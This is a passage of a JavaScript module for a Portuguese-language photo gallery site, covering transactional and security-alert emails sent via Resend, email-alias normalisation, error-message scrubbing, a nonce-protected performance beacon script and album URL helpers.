  <p ${p}>Alguém pôs ${uma ? 'o arquivo' : 'os arquivos'} de volta em <strong>${[projeto, capitulo].filter(Boolean).map(esc).join(' · ')}</strong>. No site, ${uma ? 'a foto já está oculta' : 'as fotos já estão ocultas'}. Falta apagar do Drive:</p>
  <ul style="font-size:14px;line-height:1.6;padding-left:18px">${itens.map(i => `<li><a href="https://drive.google.com/file/d/${esc(i.id)}/view">${esc(i.nome)}</a></li>`).join('')}</ul>
  <p ${p}>Se quem pediu voltou atrás, registre isso no pedido, em Pedidos, no <a href="https://fotos.lucafchala.com/dashboard">painel</a>. Depois, mostre a foto pelo olho, na galeria.</p>
  <p style="margin-top:20px;font-size:12px;color:#bbb">${dataHoraBR()}</p>
</div>`;
  try {
    const res = await fetch('https://api.resend.com/emails', {
      method: 'POST',
      signal: AbortSignal.timeout(EMAIL_TIMEOUT_MS),
      headers: { 'Authorization': `Bearer ${apiKey}`, 'Content-Type': 'application/json' },
      body: corpoResend(env, { from: 'Fotos <noreply@lucafchala.com>', to: [env.ADMIN_EMAIL], subject, html }),
    });
    return res.ok;
  } catch {
    return false;
  }
}

// Alerta de tentativas de login falhas — sem isso, um ataque de força bruta a
// /dashboard/login é silencioso: o rate limit segura o volume, mas ninguém
// fica sabendo que houve tentativa.
//
// Mesmo contrato do sendErrorAlert: nunca lança, cooldown próprio, sem corpo
// de requisição. O IP vai inteiro: é dado de segurança (LGPD art. 7º, IX +
// art. 16, I) e o que permite agir.
const LOGIN_ALERT_COOLDOWN_SECS = 1800;
let alertaDeLoginEmEnvio = false;

/**
 * @param {Env} env
 * @param {{ ip: string, attempts: number|string, windowMins: number, userAgent?: string }} info
 */
export async function sendLoginAlert(env, { ip, attempts, windowMins, userAgent }) {
  const apiKey = env.RESEND_API_KEY;
  if (!apiKey || !env.ADMIN_EMAIL) return false;
  // A trava do KV só é gravada depois de o e-mail sair: recusado, o próximo
  // tenta de novo. A do isolate segura os pedidos simultâneos enquanto isso.
  if (alertaDeLoginEmEnvio) return false;
  const cooldownKey = 'login-alert:cooldown';
  try {
    if (await env.FOTOS.get(cooldownKey)) return false;
  } catch { /* falha de KV não pode engolir o alerta nem quebrar o login */ }
  if (!(await cotaDeEmail(env, 'alerta'))) return false;

  const esc = escape;
  const html = `
<div style="font-family:sans-serif;max-width:520px;margin:0 auto;color:#1a1a1a">
  <h2 style="font-size:18px;margin-bottom:4px">🔐 Tentativas de login no painel</h2>
  <p style="color:#888;font-size:13px;margin-bottom:20px">fotos.lucafchala.com/dashboard</p>
  <p style="font-size:14px;line-height:1.6">Foram registradas <strong>${esc(attempts)}</strong> tentativas de login malsucedidas nos últimos ${esc(windowMins)} minutos.</p>
  <table style="width:100%;border-collapse:collapse;font-size:14px">
    <tr><td style="padding:8px 0;color:#666;width:120px">Origem (IP)</td><td style="padding:8px 0">${esc(ip)}</td></tr>
    ${userAgent ? `<tr><td style="padding:8px 0;color:#666;vertical-align:top">Navegador</td><td style="padding:8px 0;font-size:12px;color:#555">${esc(userAgent)}</td></tr>` : ''}
    <tr><td style="padding:8px 0;color:#666">Data</td><td style="padding:8px 0;color:#888;font-size:12px">${dataHoraBR()}</td></tr>
  </table>
  <p style="margin-top:20px;font-size:13px;line-height:1.6;color:#444">Se não foi você: troque a senha em <strong>/dashboard → Configurações</strong>. A troca também encerra todas as outras sessões abertas.</p>
  <p style="margin-top:20px;font-size:12px;color:#bbb">Próximos alertas ficam em silêncio por ${Math.round(LOGIN_ALERT_COOLDOWN_SECS / 60)} min.</p>
</div>`;

  alertaDeLoginEmEnvio = true;
  let saiu = false;
  try {
    const res = await fetch('https://api.resend.com/emails', {
      method: 'POST',
      signal: AbortSignal.timeout(EMAIL_TIMEOUT_MS),
      headers: { 'Authorization': `Bearer ${apiKey}`, 'Content-Type': 'application/json' },
      body: corpoResend(env, {
        from: 'Fotos <noreply@lucafchala.com>',
        to: [env.ADMIN_EMAIL],
        subject: '🔐 Tentativas de login no painel — fotos.lucafchala.com',
        html,
      }),
    });
    saiu = res.ok;
    if (saiu) await env.FOTOS.put(cooldownKey, '1', { expirationTtl: LOGIN_ALERT_COOLDOWN_SECS }).catch(() => {});
  } catch { /* conta como não enviado */ } finally {
    alertaDeLoginEmEnvio = false;
  }
  if (!saiu) noteDegraded('alerta de login não enviado', 'o envio falhou; a próxima tentativa de login manda de novo');
  return saiu;
}

// Alerta de varredura pelo caminho noscript do portão do Drive (#147). Mesmo
// contrato do sendLoginAlert: nunca lança, sem corpo de requisição, cooldown
// próprio. O IP vai inteiro, como no alerta de login: é o que permite agir
// (regra de WAF, consulta ao registro de consentimentos).
//
// A trava do isolate vem antes da do KV: sem ela, com o KV fora, cada
// requisição acima do limiar mandaria um e-mail.
let ultimoAlertaVarredura = 0;

/** Só para os testes: o módulo sobrevive entre um caso e outro. */
export function resetNoscriptSweepAlert() { ultimoAlertaVarredura = 0; }

/**
 * @param {Env} env
 * @param {{ ip: string, slugs: number, restritos: number, total: number, janelaHoras: number }} dados
 * @returns {Promise<boolean>} true se o e-mail saiu
 */
export async function sendNoscriptSweepAlert(env, { ip, slugs, restritos, total, janelaHoras }) {
  const apiKey = env.RESEND_API_KEY;
  if (!apiKey || !env.ADMIN_EMAIL) return false;
  if (Date.now() - ultimoAlertaVarredura < NOSCRIPT_SWEEP_ALERT_COOLDOWN_SECS * 1000) return false;
  const chave = 'noscript-sweep-alert:cooldown';
  try {
    if (await env.FOTOS.get(chave)) { ultimoAlertaVarredura = Date.now(); return false; }
    await env.FOTOS.put(chave, '1', { expirationTtl: NOSCRIPT_SWEEP_ALERT_COOLDOWN_SECS });
  } catch (e) {
    // Sem o KV, a trava do isolate ainda segura; o alerta sai assim mesmo.
    noteKvFailure('escrita', e, 'cooldown do alerta de varredura noscript');
  }
  ultimoAlertaVarredura = Date.now();
  if (!(await cotaDeEmail(env, 'alerta'))) return false;

  const esc = escape;
  const html = `
<div style="font-family:sans-serif;max-width:520px;margin:0 auto;color:#1a1a1a">
  <h2 style="font-size:18px;margin-bottom:4px">🔎 Possível varredura pelo caminho sem verificação</h2>
  <p style="color:#888;font-size:13px;margin-bottom:20px">fotos.lucafchala.com — portão do Drive</p>
  <p style="font-size:14px;line-height:1.6">O mesmo IP liberou o link do Drive de <strong>${esc(slugs)} projetos diferentes</strong> nas últimas ${esc(janelaHoras)} h pelo caminho sem Turnstile (o fallback para bloqueador de anúncios ou JavaScript desligado)${restritos ? ` — <strong>${esc(restritos)}</strong> deles família ou privados` : ''}. Quem usa bloqueador de verdade abre um ou dois.</p>
  <table style="width:100%;border-collapse:collapse;font-size:14px">
    <tr><td style="padding:8px 0;color:#666;width:160px">Origem (IP)</td><td style="padding:8px 0">${esc(ip)}</td></tr>
    <tr><td style="padding:8px 0;color:#666">Liberações sem verificação</td><td style="padding:8px 0">${esc(total)}</td></tr>
    <tr><td style="padding:8px 0;color:#666">Data</td><td style="padding:8px 0;color:#888;font-size:12px">${dataHoraBR()}</td></tr>
  </table>
  <p style="margin-top:20px;font-size:13px;line-height:1.6;color:#444">Quais projetos, horários e navegador: <strong>/dashboard → Config. → Consentimentos (CSV)</strong>, filtrando por este IP e <code>turnstile_ok = 0</code>. Para bloquear, uma regra de WAF na Cloudflare para o IP.</p>
  <p style="margin-top:20px;font-size:12px;color:#bbb">Próximos alertas deste tipo ficam em silêncio por ${Math.round(NOSCRIPT_SWEEP_ALERT_COOLDOWN_SECS / 3600)} h.</p>
</div>`;

  try {
    const res = await fetch('https://api.resend.com/emails', {
      method: 'POST',
      signal: AbortSignal.timeout(EMAIL_TIMEOUT_MS),
      headers: { 'Authorization': `Bearer ${apiKey}`, 'Content-Type': 'application/json' },
      body: corpoResend(env, {
        from: 'Fotos <noreply@lucafchala.com>',
        to: [env.ADMIN_EMAIL],
        subject: '🔎 Possível varredura de projetos — fotos.lucafchala.com',
        html,
      }),
    });
    return res.ok;
  } catch {
    return false;
  }
}

/**
 * @param {Env} env
 * @param {Pedido} req
 */
export async function sendConfirmationEmail(env, req) {
  const apiKey = env.RESEND_API_KEY;
  if (!apiKey || !req.email) return false;
  if (!(await cotaDeEmail(env))) return false;

  const esc = escape; // canonical 5-char escaper — never reintroduce the 3-char variant
  const methodLabel = /** @type {Record<string, string>} */ ({ number: 'Número da foto', url: 'Link da foto', upload: 'Arquivo enviado', galeria: 'Pedido pela galeria' })[req.method] || req.method;
  const galeria = req.origem === 'galeria';
  // Pedido da galeria: a foto não sai sozinha. O dono analisa e quem pediu
  // recebe a resposta por e-mail.
  const fecho = galeria
    ? `Recebemos o pedido. O fotógrafo vai analisar, e a resposta chega neste e-mail em até ${PEDIDO_PRAZO_DIAS} dias.`
    : `Vamos analisar o pedido, e a resposta chega neste e-mail em até ${PEDIDO_PRAZO_DIAS} dias.`;
  // O endereço é digitado por quem envia e pode ser de outra pessoa: nada de
  // texto livre volta nele. Da identificação, só o que é um número de foto.
  // Nem o nome do arquivo (na foto da turma, quem escolhe é quem enviou), nem o
  // slug de um projeto que não existe, que virava assunto do e-mail.
  const identificacao = String((galeria ? req.fotoNome : req.value) || '');
  const numeroDaFoto = /^(?:[A-Za-z]{0,5}[ _#-]?)?\d{1,8}(?:\.(?:jpe?g|png|heic|mp4|mov))?$/i.test(identificacao) ? identificacao : '';
  const titulo = req.eventId ? String(req.eventTitle || '') : '';

  const html = `
<div style="font-family:sans-serif;max-width:520px;margin:0 auto;color:#1a1a1a">
  <h2 style="font-size:18px;margin-bottom:4px">Solicitação recebida</h2>
  <p style="color:#888;font-size:13px;margin-bottom:20px">fotos.lucafchala.com</p>
  <p style="font-size:14px;line-height:1.6;margin-bottom:16px">Olá! Confirmamos o recebimento do seu pedido de remoção de foto${titulo ? ` do projeto <strong>${esc(titulo)}</strong>` : ''}.</p>
  <table style="width:100%;border-collapse:collapse;font-size:14px">
    ${titulo ? `<tr><td style="padding:8px 0;color:#666;width:120px">Projeto</td><td style="padding:8px 0"><strong>${esc(titulo)}</strong></td></tr>` : ''}
    <tr><td style="padding:8px 0;color:#666;width:120px">Tipo</td><td style="padding:8px 0">${esc(methodLabel)}</td></tr>
    ${numeroDaFoto ? `<tr><td style="padding:8px 0;color:#666">Identificação</td><td style="padding:8px 0">${esc(numeroDaFoto)}</td></tr>` : ''}
  </table>
  <p style="margin-top:24px;font-size:14px;line-height:1.6;color:#444">${esc(fecho)}</p>
  <p style="margin-top:12px;font-size:13px;line-height:1.6;color:#666">Em caso de dúvidas, fale comigo pelo <a href="https://wa.me/5511989211178" style="color:#888">WhatsApp</a> ou por <a href="mailto:suporte@lucafchala.com" style="color:#888">suporte@lucafchala.com</a>.</p>
  <p style="margin-top:16px;font-size:12px;color:#bbb">Luca F. Chala · fotos.lucafchala.com</p>
</div>`;

  const res = await fetch('https://api.resend.com/emails', {
    method: 'POST',
    signal: AbortSignal.timeout(EMAIL_TIMEOUT_MS),
    headers: { 'Authorization': `Bearer ${apiKey}`, 'Content-Type': 'application/json' },
    body: corpoResend(env, {
      from: 'Fotos <noreply@lucafchala.com>',
      to: [req.email],
      subject: titulo ? `Solicitação recebida — ${titulo}` : 'Solicitação recebida',
      html,
    }),
  });
  if (!res.ok) {
    const text = await res.text().catch(() => res.status);
    throw new Error(`Resend ${res.status}: ${text}`);
  }
  return true;
}

// Apelidos de e-mail no código do portão do Drive. Um apelido entrega na MESMA
// caixa que o endereço base, então, sem isto, `ana+1@`, `ana+2@`… multiplicavam
// o limite por endereço (EMAIL_CODE_PER_ADDRESS_PER_HOUR) e permitiam encher a
// caixa de alguém pelo site.
//
// - `+etiqueta` (Gmail, Outlook, iCloud, Proton, Fastmail…): RECUSADO, com
//   mensagem dizendo como seguir — quem usa apelido sabe o endereço base.
// - Pontos no Gmail (`a.n.a@` = `ana@`): NÃO recusados (muita gente tem ponto
//   no endereço de verdade), mas contam como um endereço só no limite.
//   googlemail.com é o mesmo serviço que gmail.com.
//
// `chave` é o que vai (como hash) para o limite por endereço; o e-mail enviado
// continua sendo o digitado.
/**
 * @param {string} email já validado por EMAIL_RE e em minúsculas
 * @returns {{ ok: true, chave: string } | { ok: false, motivo: 'apelido' }}
 */
export function emailCanonico(email) {
  const at = email.lastIndexOf('@');
  const local = email.slice(0, at);
  let dominio = email.slice(at + 1);
  if (local.includes('+')) return { ok: false, motivo: 'apelido' };
  if (dominio === 'googlemail.com') dominio = 'gmail.com';
  const base = dominio === 'gmail.com' ? local.replace(/\./g, '') : local;
  return { ok: true, chave: `${base}@${dominio}` };
}

// Código do último recurso do portão do Drive (ver EMAIL_CODE_* em
// config.js). Só o código e o título do projeto — nada de link do Drive no
// e-mail: o link continua saindo só pelo portão, depois do aceite dos Termos.
// Devolve true ou LANÇA, como sendConfirmationEmail: quem chama precisa
// distinguir "Resend recusou" para avisar a pessoa na hora.
/**
 * @param {Env} env
 * @param {{ to: string, code: string, eventTitle: string, ttlMin: number }} m
 */
export async function sendDriveCodeEmail(env, { to, code, eventTitle, ttlMin }) {
  const apiKey = env.RESEND_API_KEY;
  if (!apiKey) throw new Error('RESEND_API_KEY ausente');
  const esc = escape;
  const html = `
<div style="font-family:sans-serif;max-width:520px;margin:0 auto;color:#1a1a1a">
  <h2 style="font-size:18px;margin-bottom:4px">Seu código de acesso</h2>
  <p style="color:#888;font-size:13px;margin-bottom:20px">fotos.lucafchala.com — ${esc(eventTitle)}</p>
  <p style="font-size:32px;letter-spacing:6px;font-weight:700;margin:16px 0">${esc(code)}</p>
  <p style="font-size:14px;line-height:1.6;color:#444">Digite este código na página do projeto para liberar as fotos. Ele vale por ${esc(ttlMin)} minutos.</p>
  <p style="font-size:13px;line-height:1.6;color:#666">Não pediu este código? Pode ignorar este e-mail — sem o código, nada acontece. Seu e-mail não é guardado pelo site.</p>
  <p style="margin-top:16px;font-size:12px;color:#bbb">Luca F. Chala · fotos.lucafchala.com</p>
</div>`;
  const res = await fetch('https://api.resend.com/emails', {
    method: 'POST',
    signal: AbortSignal.timeout(EMAIL_TIMEOUT_MS),
    headers: { 'Authorization': `Bearer ${apiKey}`, 'Content-Type': 'application/json' },
    body: corpoResend(env, {
      from: 'Fotos <noreply@lucafchala.com>',
      to: [to],
      subject: `${code} é o seu código — ${eventTitle}`,
      html,
    }),
  });
  if (!res.ok) {
    const text = await res.text().catch(() => res.status);
    throw new Error(`Resend ${res.status}: ${text}`);
  }
  return true;
}

// Percentual de visitas que enviam o beacon de performance. Cada envio custa
// uma requisição de Worker (cota gratuita: 100 mil/dia), então amostramos: 10%
// já dá volume de sobra para medir tendência sem competir com o tráfego real.
const PERF_SAMPLE_RATE = 0.1;

// Limites do relato de erros de JavaScript que viaja no beacon de performance.
// Os dois lados usam os mesmos números: o cliente já entrega aparado, o
// servidor aplica de novo porque o corpo pode ser forjado.
export const PERF_ERR_MAX = 3;
export const PERF_ERR_LEN = 200;

// Deixa de uma mensagem de erro só o que ajuda a achar o defeito: sem URL
// (com o caminho e a query que ela carrega), sem e-mail, sem token comprido
// (slug de pedido, id do Drive, sessão) e sem quebra de linha. Mensagem de erro
// do browser cita valores da página, e a página do evento tem nome de cliente
// e id de pasta — nada disso deve parar num log.
//
// CÓPIA: perfBootScript() repete esta função à mão dentro do script emitido (o
// browser não importa nada de fora do template literal). tests/perf-beacon.test.js
// extrai a cópia do texto do script e compara as saídas.
/** @param {unknown} v */
export function limparMensagemErro(v) {
  return String(v == null ? '' : v)
    .slice(0, 2000)
    .replace(/[a-z][a-z0-9+.-]*:\/\/[^\s)'"]*/gi, '<url>')
    .replace(/[\w.+-]+@[\w-]+(?:\.[\w-]+)+/g, '<email>')
    .replace(/\?[^\s)'"]+/g, '?')
    .replace(/[A-Za-z0-9_-]{24,}/g, '<tok>')
    .replace(/\s+/g, ' ')
    .trim()
    .slice(0, PERF_ERR_LEN);
}

// Depois de quanto tempo o esqueleto passa a DIZER que está esperando.
//
// O par com o atraso de 600 ms do CSS (`.thumb.loading::after`): abaixo dele
// não se mostra nada, porque anunciar uma espera curta é o que a faz ser
// percebida. Acima de 4 s a espera já é evidente, e aí o silêncio é que
// incomoda — o rótulo troca "um retângulo cinza pulsando" por "isto está
// carregando". Só vale para miniatura visível na hora em que o timer dispara:
// marcar as de baixo da dobra faria o visitante rolar até um "carregando…"
// que na verdade nem tinha começado a baixar.
const IMG_SLOW_MS = 4000;

// Script no <head>: precisa existir antes das <img> serem parseadas, senão
// uma imagem já em cache assenta antes dos listeners existirem e o shimmer
// gira para sempre. Duração vem de Resource Timing do próprio browser —
// cross-origin (fotos são do Google) zera os tempos detalhados sem
// Timing-Allow-Origin, mas `duration` continua exposto.
//
// A galeria NÃO carrega mais `onload=`/`onerror=` por <img>. Dois motivos:
// `load` e `error` não borbulham, mas CAPTURAM, então um par de listeners no
// documento cobre toda foto que existir — inclusive as que entram depois — e
// handler inline é justamente o que a CSP estrita (a aplicada, #126) não
// executa. O `<picture>` do
// `srcset` também obrigava: com ele o pai da <img> passa a ser o <picture>,
// não o `.thumb`, e por isso imgSettled sobe por `closest('.thumb')`.
//
// EM `document`, NÃO EM `window` — e isto não é preferência de estilo. Medido
// no Chromium: com o listener na window, `load` de <img> chega ZERO vezes
// (`error` chega, porque erro de recurso também é disparado na window como
// ErrorEvent). No document, os dois chegam. A versão errada não falha
// barulhento: a varredura de `img.complete` do DOMContentLoaded ainda assenta
// as fotos que chegaram cedo, então a galeria parece funcionar e só as fotos
// mais lentas — exatamente as que precisam do esqueleto — giram para sempre.
//
// A varredura de `img.complete` no DOMContentLoaded é cinto de segurança: hoje
// nada escapa (o bloco está no <head>), e ela existe para o dia em que alguém
// mover isto para o fim do <body> sem perceber o acoplamento.
//
// A capa que falhou na rota /f/ (Worker, KV ou R2 com problema, #137) volta ao
// lh3 antes de contar como erro: só a segunda falha deixa o cartão sem foto. A
// que carrega depois de uma falha limpa a marca: no destaque são duas imagens no
// mesmo cartão, e a varredura pode ver a falha antes do evento de erro.
//
// Um beacon por visita (visibilitychange), não por imagem — evitaria repetir
// o mesmo problema de cota que descartou o cache via Worker.
//
// NONCE OBRIGATÓRIO. A versão anterior omitia o atributo quando o argumento
// vinha vazio (`<script${nonce ? …}>`), o que produzia um bloco inline que a
// política estrita bloqueia — e a invariante da CI não pegaria, porque ela
// lê o TEXTO da marcação e ali o `nonce=` aparece dentro do ternário. Ou seja:
// um <script> sem nonce que passa por um gate cujo nome é "todo <script>
// carrega nonce". (Quem pega é tests/rendered-pages.test.js, que confere a
// página RENDERIZADA.)
//
// Hoje os dois chamadores sempre passam o nonce da requisição, então isto
// nunca acontece — e é exatamente por isso que a hora de fechar é agora, antes
// de existir um terceiro chamador que esqueça. Devolver string vazia (em vez
// de lançar) mantém a decisão do arquivo: telemetria não derruba página.
/**
 * @param {string} page
 * @param {boolean} enabled
 * @param {string} nonce nonce da requisição — sem ele o script não é emitido
 */
export function perfBootScript(page, enabled, nonce = '') {
  if (!nonce) {
    // Mensagem sem a palavra literal com sinal de menor: a invariante da CI
    // varre o texto do arquivo e não distingue string de marcação emitida —
    // escrever a tag aqui reprovaria o gate com a própria explicação dele.
    noteDegraded(
      'script de performance não emitido',
      'perfBootScript() foi chamado sem nonce; a página perde o shimmer e o beacon, mas não ganha um bloco inline que a CSP estrita bloquearia'
    );
    return '';
  }
  return `<script nonce="${escape(nonce)}">(function(){
  var busy=function(el,on){if(!el)return;if(on)el.setAttribute('aria-busy','true');else el.removeAttribute('aria-busy');};
  window.imgSettled=function(img,ok){var p=img&&img.closest?img.closest('.thumb'):null;if(!p)return;p.classList.remove('loading','slow');busy(p,false);p.classList.toggle('failed',!ok);if(img.style)img.style.opacity=ok?'':'0';};
  function lh3(t){var m=/[/]f[/]([A-Za-z0-9_-]+)[/]([0-9]+)(j?)[?]k=/.exec(t.currentSrc||t.src||''),p=t.parentNode,s,i;if(!m)return false;
    t.removeAttribute('srcset');if(p&&p.nodeName==='PICTURE'){s=p.querySelectorAll('source');for(i=0;i<s.length;i++)p.removeChild(s[i]);}
    t.src='https://lh3.googleusercontent.com/d/'+m[1]+'=w'+m[2]+(m[3]?'':'-rw');return true;}
  function settle(e){var t=e.target;if(!t||t.tagName!=='IMG'||!t.closest||!t.closest('.thumb,.dq-cartao'))return;if(e.type==='error'&&lh3(t))return;window.imgSettled(t,e.type==='load');}
  document.addEventListener('load',settle,true);
  document.addEventListener('error',settle,true);
  addEventListener('DOMContentLoaded',function(){
    var pend=document.querySelectorAll('.thumb.loading img'),i;
    for(i=0;i<pend.length;i++){if(pend[i].complete&&(pend[i].naturalWidth>0||!lh3(pend[i])))window.imgSettled(pend[i],pend[i].naturalWidth>0);}
    setTimeout(function(){
      var still=document.querySelectorAll('.thumb.loading'),vis=[],k,r;
      for(k=0;k<still.length;k++){r=still[k].getBoundingClientRect();if(r.bottom>0&&r.top<innerHeight)vis.push(still[k]);}
      for(k=0;k<vis.length;k++)vis[k].classList.add('slow');
    },${IMG_SLOW_MS});
  });
  window.perfMark=function(k,v){var m=window.__perf;if(m&&k in m.marks)m.marks[k]=v;};
  window.perfCount=function(k){var m=window.__perf;if(m&&typeof m.marks[k]==='number')m.marks[k]++;};
${enabled ? `  if(Math.random()>=${PERF_SAMPLE_RATE})return;
  var m={page:${JSON.stringify(page)},marks:{filterMs:null,navCount:0}};
  window.__perf=m;
  function pct(a,q){if(!a.length)return null;var s=a.slice().sort(function(x,y){return x-y;});return Math.round(s[Math.min(s.length-1,Math.floor(s.length*q))]);}
  var obs=[],cls=0,cws=0,cwf=0,cwl=0,ix={},nix=0,errs=[],seen={};
  function watch(type,fn,extra){
    try{
      var o=new PerformanceObserver(function(l){fn(l.getEntries());});
      var c={type:type,buffered:true},x;
      if(extra)for(x in extra)c[x]=extra[x];
      o.observe(c);obs.push([o,fn]);
    }catch(e){}
  }
  watch('layout-shift',function(es){
    for(var i=0;i<es.length;i++){
      var e=es[i];
      if(e['hadRecentInput'])continue;
      if(cws&&e.startTime-cwl<1000&&e.startTime-cwf<5000){cws+=e['value'];}else{cws=e['value'];cwf=e.startTime;}
      cwl=e.startTime;
      if(cws>cls)cls=cws;
    }
  });
  watch('event',function(es){
    for(var i=0;i<es.length;i++){
      var e=es[i],id=e['interactionId'];
      if(!id)continue;
      if(!(id in ix)){if(nix>=500)continue;nix++;ix[id]=0;}
      if(e.duration>ix[id])ix[id]=e.duration;
    }
  },{durationThreshold:40});
  function clean(v){return String(v==null?'':v).slice(0,2000).replace(/[a-z][a-z0-9+.-]*:\\/\\/[^\\s)'"]*/gi,'<url>').replace(/[\\w.+-]+@[\\w-]+(?:\\.[\\w-]+)+/g,'<email>').replace(/\\?[^\\s)'"]+/g,'?').replace(/[A-Za-z0-9_-]{24,}/g,'<tok>').replace(/\\s+/g,' ').trim().slice(0,${PERF_ERR_LEN});}
  function report(k,v){
    if(errs.length>=${PERF_ERR_MAX})return;
    var t=clean(v);
    if(!t||seen['$'+t])return;
    seen['$'+t]=1;errs.push({k:k,m:t});
  }
  window.addEventListener('error',function(e){if(e&&e.message)report('error',e.message);});
  window.addEventListener('unhandledrejection',function(e){var r=e&&e.reason,t=r&&r.message?r.message:r;if(!/^Transition was /.test(t))report('rejection',t);});
  var sent=false;
  function flush(){
    if(sent)return;sent=true;
    var imgs=[],nav=null,lcp=null,fcp=null,inp=null,i;
    try{
      for(i=0;i<obs.length;i++){obs[i][1](obs[i][0].takeRecords());}
      var ds=[];
      for(var id in ix)ds.push(ix[id]);
      ds.sort(function(a,b){return b-a;});
      if(ds.length)inp=Math.round(ds[Math.min(ds.length-1,Math.floor(ds.length/50))]);
    }catch(e){}
    try{
      var rs=performance.getEntriesByType('resource');
      for(i=0;i<rs.length;i++){if(rs[i].initiatorType==='img'&&rs[i].duration>0)imgs.push(rs[i].duration);}
      var ns=performance.getEntriesByType('navigation')[0];
      if(ns)nav={ttfb:Math.round(ns.responseStart),dcl:Math.round(ns.domContentLoadedEventEnd),load:Math.round(ns.loadEventEnd)};
      var le=performance.getEntriesByType('largest-contentful-paint');
      if(le.length)lcp=Math.round(le[le.length-1].startTime);
      var fe=performance.getEntriesByName('first-contentful-paint');
      if(fe.length)fcp=Math.round(fe[0].startTime);
    }catch(e){}
    var body=JSON.stringify({page:m.page,fcp:fcp,lcp:lcp,nav:nav,imgCount:imgs.length,imgP50:pct(imgs,.5),imgP95:pct(imgs,.95),filterMs:m.marks.filterMs,navCount:m.marks.navCount,vw:innerWidth,inp:inp,cls:Math.round(cls*1000)/1000,errs:errs});
    try{navigator.sendBeacon('/api/perf',new Blob([body],{type:'application/json'}));}catch(e){}
  }
  addEventListener('visibilitychange',function(){if(document.visibilityState==='hidden')flush();});
  addEventListener('pagehide',flush);` : ''}
})();</script>`;
}

// O endereço público de um álbum que tem domínio próprio (entrenos2026.com):
// é ele que vai no canonical, no cartão de link, no sitemap e no QR code. Os
// outros álbuns seguem em fotos.lucafchala.com. Ver DOMINIOS_DE_ALBUM.
/**
 * @param {string} slug
 * @returns {string} origem sem barra no fim
 */
export function origemDoAlbum(slug) {
  const dono = paiDoAlbum(slug) || slug;
  for (const [dominio, a] of Object.entries(DOMINIOS_DE_ALBUM)) if (a.slug === dono) return `https://${dominio}`;
  return 'https://fotos.lucafchala.com';
}

// ---------------------------------------------------------------------------
// O evento só para aprovados mora no domínio do álbum (v6.3.0)
// ---------------------------------------------------------------------------
// Ele é um projeto à parte (a pasta do Drive fica FORA da do álbum, que é
// pública por link), mas para quem visita é um evento do álbum:
// "entrenos2026.com/<slug>", com o visual de lá. As funções de endereço acima
// e abaixo só recebem o slug; quem diz de que álbum o filho é é este registro,
// atualizado a cada leitura da lista de projetos (getEvents e saveEvents). Toda
// página lê a lista antes de desenhar, então o registro está sempre em dia.
/** @type {Map<string, string>} */
let _filhos = new Map();
/** @param {Evento[]} lista */
function lembraFilhos(lista) {
  /** @type {Map<string, string>} */
  const m = new Map();
  for (const e of Array.isArray(lista) ? lista : []) {
    if (!e || e.accessType !== 'aprovacao' || typeof e.albumPai !== 'string' || typeof e.slug !== 'string') continue;
    if (e.albumPai !== e.slug && temDominioProprio(e.albumPai)) m.set(e.slug, e.albumPai);
  }
  _filhos = m;
}
/**
 * O álbum com domínio próprio de que este projeto é um evento só para
 * aprovados, ou ''.
 * @param {string | undefined} slug
 */
export function paiDoAlbum(slug) {
  return (slug && _filhos.get(slug)) || '';
}
/**
 * Os eventos só para aprovados de um álbum.
 * @param {Evento[]} eventos
 * @param {string} slugDoAlbum
 */
export function filhosDoAlbum(eventos, slugDoAlbum) {
  return (Array.isArray(eventos) ? eventos : []).filter(e => e && e.accessType === 'aprovacao' && e.albumPai === slugDoAlbum && e.slug !== slugDoAlbum);
}

/**
 * A "marca" das páginas de um álbum com domínio próprio (v3.7.1, pedido do
 * dono: "o principal é o entrenos; o fotos é só a base de operações"): ícone,
 * ícone da tela inicial, nome no cartão de link. Sem domínio próprio: null (as
 * páginas seguem com a marca do fotos e o manifest dele).
 * @param {string} slug
 * @returns {{ icone: string, apple: string, siteName: string, nome: string, aviso?: string } | null}
 */
export function marcaDoAlbum(slug) {
  const dono = paiDoAlbum(slug) || slug;
  const a = Object.values(DOMINIOS_DE_ALBUM).find(x => x.slug === dono);
  return a ? { icone: '/icon-entrenos.svg', apple: '/apple-touch-entrenos.png', siteName: `${a.titulo} · ${a.linha}`, nome: a.titulo, aviso: a.aviso } : null;
}

/**
 * Quem faz o álbum, numa frase: para as páginas que pedem alguma coisa a quem entra.
 * @param {{ autoria?: string, aviso?: string }} album
 */
export const quemFazOAlbum = album => [album.autoria, album.aviso].filter(Boolean).join(' ');

/**
 * O começo dos links da galeria NESTA página (v3.8.3): no domínio do próprio
 * álbum, a raiz ("entrenos2026.com/piauifut"); em qualquer outro endereço,
 * "/galeria/<slug>".
 * @param {string} slug
 * @param {string} [host] o host do pedido
 */
export function baseDaGaleria(slug, host = '') {
  const h = String(host || '').toLowerCase().replace(/^www\./, '');
  const doHost = Object.hasOwn(DOMINIOS_DE_ALBUM, h) ? DOMINIOS_DE_ALBUM[h].slug : '';
  if (doHost && doHost === slug) return '';
  // O evento só para aprovados, no domínio do álbum: "entrenos2026.com/<slug>".
  if (doHost && paiDoAlbum(slug) === doHost) return `/${slug}`;
  return `/galeria/${slug}`;
}

/**
 * O endereço público de um evento do álbum (canonical, cartão de link).
 * @param {string} slug @param {string} cap
 */
export function enderecoDoEvento(slug, cap) {
  if (paiDoAlbum(slug)) return `${origemDoAlbum(slug)}/${slug}/${cap}`;
  const temDominio = Object.values(DOMINIOS_DE_ALBUM).some(a => a.slug === slug);
  return temDominio ? `${origemDoAlbum(slug)}/${cap}` : `${origemDoAlbum(slug)}/galeria/${slug}/${cap}`;
}

/**
 * O endereço PRINCIPAL da galeria de um álbum (v3.7.1, pedido do dono): com
 * domínio próprio, a raiz dele ("https://entrenos2026.com/", sem
 * /galeria/<slug>); senão, /galeria/<slug> no site.
 * @param {string} slug
 */
export function enderecoDoAlbum(slug) {
  const origem = origemDoAlbum(slug);
  if (paiDoAlbum(slug)) return `${origem}/${slug}`;
  return Object.values(DOMINIOS_DE_ALBUM).some(a => a.slug === slug) ? `${origem}/` : `${origem}/galeria/${slug}`;
}

/**
 * O link de UMA foto (v3.9.0): a página do evento (ou do álbum) com
 * "?foto=<ID>". É o formato único do site: a galeria, o compartilhar, a
 * busca pelo rosto e os e-mails usam este; o servidor lê o parâmetro e o
 * cartão do WhatsApp mostra a própria foto. O "#foto=" antigo continua
 * abrindo na galeria.
 * @param {string} slug
 * @param {string} cap '' = a galeria do álbum, sem capítulo
 * @param {string} id
 */
export function enderecoDaFoto(slug, cap, id) {
  return `${cap ? enderecoDoEvento(slug, cap) : enderecoDoAlbum(slug)}?foto=${encodeURIComponent(id)}`;
}

// ---------------------------------------------------------------------------
